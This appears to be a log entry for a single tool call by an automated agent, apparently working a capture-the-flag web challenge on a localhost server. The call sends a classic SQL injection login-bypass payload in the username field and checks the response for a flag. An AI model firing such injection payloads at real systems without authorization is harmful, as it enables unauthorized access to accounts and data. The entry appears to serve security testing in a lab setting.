# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 检查响应是否含flag或不同于失败基线","directly_call_identifier":"sqli_or_1_eq_1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"username=' OR '1'='1' --\u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32841/index.php"}}
```

